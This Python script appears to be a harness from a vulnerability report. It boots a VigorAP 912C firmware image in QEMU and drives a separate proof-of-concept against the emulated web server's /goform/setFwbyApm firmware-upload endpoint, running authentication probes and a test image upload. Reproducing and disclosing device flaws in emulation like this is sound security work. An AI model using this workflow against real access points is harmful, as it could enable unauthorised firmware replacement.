#!/usr/bin/env python3
"""B14-10 PoC emulation driver.

Boots the vendor rootfs (ap912c_g1765_1415.all) in qemu-system-mips with the same configuration
as emulation_evidence/run_vm.py stage "ui" (Debian 4.19 malta kernel, PCnet NIC, LD_PRELOAD MTD
shim, /sbin/reboot stub), waits until goahead serves /login.asp and then drives the live
goahead with the setFwbyApm PoC (setFwbyApm_poc.py).

usage: poc_emu.py <report_dir> [poc|check]
   poc  : auth probes + real upload of a 64 KiB text image through /goform/setFwbyApm
   check: auth probes only (nothing is staged / written)
   altcheck: like check, but the guest first changes the admin password (nvram_set) to probe which
             Authorization fields are compared against it

prerequisites (server):
  unzip -p "VigorAP 912C_v1.4.15.zip" ap912c_g1765_1415.all > <report_dir>/_work/extract/ap912c_g1765_1415.all
  unsquashfs -offset 1507328 -d <report_dir>/_work/extract/rootfs <report_dir>/_work/extract/ap912c_g1765_1415.all
  clang (target mips-linux-gnu), qemu-system-mips, ~/datasets/kernels/mipseb, python3
  export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
  python poc/emu/poc_emu.py <report_dir> poc      # ~75 s, logs go to <report_dir>/_work/emu/
The emulated "firmware" partition is a 16 MiB RAM file (/dev/mtd1) - no real device is touched.
"""
import os, sys, time, gzip, subprocess as sp, socket, stat, signal, shlex, json, re
from pathlib import Path

R = Path(sys.argv[1]).resolve()
MODE = sys.argv[2] if len(sys.argv) > 2 else "poc"
W = R / "_work"; S = Path(__file__).resolve().parent; out = W / "emu"; out.mkdir(parents=True, exist_ok=True)
root = W / "extract" / "rootfs"
if not (root / "bin" / "goahead").exists():
    sys.exit("rootfs missing: unpack the firmware to %s first (see docstring)" % root)
POC = S.parent / "setFwbyApm_poc.py"
sys.path.insert(0, str(S.parent))
import setFwbyApm_poc as poc
kernels = Path.home() / "datasets/kernels/mipseb"
kernel = kernels / "vmlinux-4.19.0-21-4kc-malta"
ip = "192.168.1.2"
PY = sys.executable

def log(msg):
    print(time.strftime("%H:%M:%S"), msg, flush=True)

# ---- vendor VM must not be running twice
if sp.run(["pgrep", "-af", "^([^ ]*/)?qemu-system-[^ ]+ .*%s/" % re.escape(str(W))], stdout=sp.DEVNULL).returncode == 0:
    sys.exit("A VM from this report is still active.")

# ---- MTD shim (guest only)
shim = out / "b14-mtd.so"
if not shim.exists() or shim.stat().st_mtime < (S / "mtd_poc.c").stat().st_mtime:
    sp.check_call(["clang", "--target=mips-linux-gnu", "-mabi=32", "-march=mips32r2", "-msoft-float", "-fuse-ld=lld",
                   "-ffreestanding", "-shared", "-fPIC", "-nostdlib", "-O2", "-Wl,--hash-style=sysv",
                   "-Wl,-soname,b14-mtd.so", "-Wall", "-Wextra", "-o", str(shim), str(S / "mtd_poc.c")])
log("mtd shim built")

# ---- initramfs (newc, uid/gid 0); same layout as run_vm.py stage "ui"
initrd = out / "boot.cpio.gz"
t0 = time.time()
with gzip.open(initrd, "wb", compresslevel=2) as archive:
    inode = 0
    def add(name, mode, data=b"", device=(0, 0)):
        global inode
        inode += 1
        name = os.fsencode(name) + b"\x00"
        fields = (inode, mode, 0, 0, 2 if stat.S_ISDIR(mode) else 1, 0, len(data), 0, 0, *device, len(name), 0)
        header = b"070701" + b"".join(b"%08x" % v for v in fields) + name
        archive.write(header + b"\0" * (-len(header) % 4))
        archive.write(data + b"\0" * (-len(data) % 4))
    for path in sorted(root.rglob("*")):
        rel = str(path.relative_to(root))
        if rel == "sbin/reboot":            # record reset requests instead of rebooting
            add(rel, 0o100755, (S / "guest-reboot.sh").read_bytes())
            continue
        mode = path.lstat().st_mode
        if stat.S_ISLNK(mode):
            data = os.fsencode(os.readlink(path))
        elif stat.S_ISREG(mode):
            data = path.read_bytes()
        elif stat.S_ISDIR(mode):
            data = b""
        else:
            raise ValueError(path)
        add(rel, mode, data)
    add("dev/console", stat.S_IFCHR | 0o600, device=(5, 1))
    add("dev/null", stat.S_IFCHR | 0o666, device=(1, 3))
    for mod in ("mii.ko", "pcnet32.ko"):
        add(mod, 0o100600, (kernels / "modules" / mod).read_bytes())
    add("lib/b14-mtd.so", 0o100755, shim.read_bytes())
    add("b14-mtd", 0o100444,
        b'dev:    size   erasesize  name\nmtd0: 00100000 00010000 "Config"\nmtd1: 01000000 00010000 "firmware"\n')
    add("nor-blank", 0o100600, b"\xff" * 1048576)
    add("fw-blank", 0o100600, b"\xff" * 16777216)     # 16 MiB, compresses to a few KiB
    if MODE == "altcheck":
        add("altcheck", 0o100444, b"")               # guest changes the admin password after boot
    add("init", 0o100755, (S / "guest-init-poc.sh").read_bytes())
    add("TRAILER!!!", 0)
log("initramfs built (%d bytes, %.0fs)" % (initrd.stat().st_size, time.time() - t0))

def port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0)); return s.getsockname()[1]
ports = {80: port(), 443: port()}
while ports[443] == ports[80]:
    ports[443] = port()
network = "user,model=pcnet,restrict=on,net=192.168.1.0/24,host=192.168.1.254"
for public, local in ports.items():
    network += ",hostfwd=tcp:127.0.0.1:%d-%s:%d" % (local, ip, public)
cmd = ["qemu-system-mips", "-M", "malta", "-cpu", "24Kf", "-m", "256", "-display", "none",
       "-serial", "stdio", "-monitor", "none", "-no-reboot", "-kernel", str(kernel),
       "-initrd", str(initrd), "-append", "console=ttyS0,115200 rdinit=/init rootfstype=ramfs stage=ui",
       "-nic", network, "-serial", "file:" + str(out / "guest.log")]
(out / "qemu.txt").write_text(shlex.join(cmd) + "\n")

def run_json(**kw):
    (out / "run.json").write_text(json.dumps(dict(stage="ui+poc", mode=MODE, pid=vm.pid, guest_ip=ip,
                                    host_ports=ports, **kw), indent=2) + "\n")

def raise_exit(signum, frame):
    raise SystemExit(128 + signum)
for sg in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT):
    signal.signal(sg, raise_exit)

vm = None
events = []
def event(name, **kw):
    kw["t"] = round(time.time() - start, 2); kw["event"] = name
    events.append(kw); log(json.dumps(kw))

start = time.time()
with (out / "console.log").open("wb") as serial, (out / "qemu.err").open("wb") as err:
    vm = sp.Popen(cmd, stdin=sp.DEVNULL, stdout=serial, stderr=err)
    run_json(exit=None, seconds=None)
    log("qemu pid %d ports %s" % (vm.pid, ports))
    try:
        # --- wait for the vendor web server
        ready = False
        resp = b""
        while vm.poll() is None and time.time() - start < 230:
            try:
                resp, errx = poc.raw_request("127.0.0.1", ports[80], poc.http_get("/login.asp"), timeout=4)
                if resp.startswith(b"HTTP/1.0 200") and b"Login Page" in resp:
                    ready = True
                    break
            except OSError:
                pass
            time.sleep(2)
        event("web_ready" if ready else "web_not_ready", http=poc.status_line(resp))
        if not ready:
            raise SystemExit("web server did not come up")

        def poc_run(tag, extra, wait_after=0):
            (out / tag).mkdir(exist_ok=True)
            args = [PY, "-I", str(POC), "--host", "127.0.0.1", "--port", str(ports[80]),
                    "--out", str(out / tag)] + extra
            r = sp.run(args, capture_output=True, text=True)
            (out / (tag + ".txt")).write_text(
                "$ " + shlex.join(args).replace(str(POC), "poc/setFwbyApm_poc.py")
                + "\n" + r.stdout + ("\nstderr: " + r.stderr if r.stderr.strip() else "") + "\nexit=%d\n" % r.returncode)
            event("poc", tag=tag, rc=r.returncode, tail=r.stdout.strip().splitlines()[-1][:200] if r.stdout.strip() else "")
            if wait_after:
                time.sleep(wait_after)

        poc_run("poc_check", ["--check-only"], wait_after=3)
        if MODE == "altcheck":       # which Basic fields must carry the password when it is NOT the default?
            poc_run("poc_alt_user_admin", ["--check-only", "--user", "admin", "--password", "Zz9qWm2x"])
            poc_run("poc_alt_user_is_pw", ["--check-only", "--user", "Zz9qWm2x", "--password", "Zz9qWm2x"])
            poc_run("poc_alt_user_root", ["--check-only", "--user", "root", "--password", "Zz9qWm2x"])
        if MODE == "poc":
            poc_run("poc_upload", ["--size", "65536"])
            # let the guest monitor dump the emulated flash partition
            deadline = time.time() + 75
            while time.time() < deadline and vm.poll() is None:
                g = (out / "guest.log").read_bytes() if (out / "guest.log").exists() else b""
                if b"=== B14 end pocmon ===" in g:
                    break
                time.sleep(2)
            time.sleep(3)
        r, e = poc.raw_request("127.0.0.1", ports[80], poc.http_get("/login.asp"), timeout=8)
        (out / "after_login.asp").write_bytes(r)
        event("after", http=poc.status_line(r), error=e)
    finally:
        if vm.poll() is None:
            vm.terminate()
            try:
                vm.wait(timeout=10)
            except sp.TimeoutExpired:
                vm.kill(); vm.wait()
        run_json(exit=vm.returncode, seconds=round(time.time() - start, 2))
        (out / "events.json").write_text(json.dumps(events, indent=2) + "\n")
log("done, qemu exit=%s" % vm.returncode)
